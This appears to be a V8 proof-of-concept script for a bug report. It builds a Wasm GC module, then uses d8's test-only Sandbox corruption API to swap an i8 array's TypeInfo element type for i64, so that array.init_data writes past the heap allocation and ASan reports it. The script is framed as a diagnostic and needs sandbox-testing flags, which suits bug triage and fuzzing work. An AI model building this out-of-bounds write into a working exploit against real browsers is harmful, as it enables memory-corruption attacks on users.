// Isolated ASan diagnostic for Wasm GC array.init_data TypeInfo/layout mismatch.
// Requires --sandbox-testing and the test-only memory-corruption API. This is
// NOT a normal-JavaScript trigger and does not inspect adjacent heap contents.
// The intended signal is ASan's source-level report for a write past the i8
// WasmArray allocation after deliberately corrupting its sandbox metadata.

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.readObjectField !== 'function' ||
    typeof Sandbox.getObjectAt !== 'function') {
  throw new Error('required sandbox-testing diagnostic APIs unavailable');
}

d8.file.execute('pocs/lib/wasm-module-builder.js');

const builder = new WasmModuleBuilder();
const $i8 = builder.addArray(kWasmI8, {mutability: true});
const $i64 = builder.addArray(kWasmI64, {mutability: true});
const bytes = Array.from({length: 512}, (_, i) => (i * 29 + 0x41) & 0xff);
const $data = builder.addPassiveDataSegment(bytes);

builder.addFunction('alloc_i8', makeSig([kWasmI32], [wasmRefType($i8)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i8])
    .exportFunc();
builder.addFunction('alloc_i64', makeSig([kWasmI32], [wasmRefType($i64)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i64])
    .exportFunc();
builder.addFunction(
    'init_i8',
    makeSig([wasmRefType($i8), kWasmI32, kWasmI32, kWasmI32], []))
    .addBody([
      kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2, kExprLocalGet, 3,
      kGCPrefix, kExprArrayInitData, $i8, $data,
    ])
    .exportFunc();
builder.addFunction('get_i8',
    makeSig([wasmRefType($i8), kWasmI32], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU, $i8])
    .exportFunc();

const {alloc_i8, alloc_i64, init_i8, get_i8} = builder.instantiate().exports;
const wide = alloc_i64(1);
const dst = alloc_i8(64);
%WasmTierUpFunction(init_i8);
init_i8(dst, 0, 0, 64);
if (get_i8(dst, 0) !== bytes[0] || get_i8(dst, 63) !== bytes[63]) {
  throw new Error('valid control array.init_data failed');
}
print('CONTROL_OK valid i8 array.init_data len=64');

const mapTagged = Sandbox.readObjectField(dst, 0);
const map = Sandbox.getObjectAt(mapTagged);
const typeInfoTagged = Sandbox.readObjectField(map, 0x14);
const typeInfo = Sandbox.getObjectAt(typeInfoTagged);
const oldElementType = Sandbox.readObjectField(typeInfo, 0x8);
const wideMap = Sandbox.getObjectAt(Sandbox.readObjectField(wide, 0));
const wideTypeInfo = Sandbox.getObjectAt(Sandbox.readObjectField(wideMap, 0x14));
const i64ElementType = Sandbox.readObjectField(wideTypeInfo, 0x8);
const stride = Sandbox.readObjectField(map, 9, 8); // Map::WasmByte1
if (stride !== 1 || oldElementType === i64ElementType) {
  throw new Error('unexpected metadata; refusing to mutate');
}
print('READY_TO_MUTATE stride=' + stride + ' old=' + oldElementType +
      ' widened=' + i64ElementType + ' passive_bytes=' + bytes.length);

// Test-only corruption: module immediate remains i8/numeric, while runtime's
// TypeInfo lookup will report i64. The valid passive segment has 512 bytes, so
// the source range remains in bounds; logical destination length is 64 i8 slots.
Sandbox.corruptObjectField(typeInfo, 0x8, i64ElementType, 32);
print('MUTATED; triggering init_i8');
init_i8(dst, 0, 0, 64);
print('RETURNED_WITHOUT_ASAN_REPORT');
Sandbox.corruptObjectField(typeInfo, 0x8, oldElementType, 32);
print('TYPEINFO_RESTORED');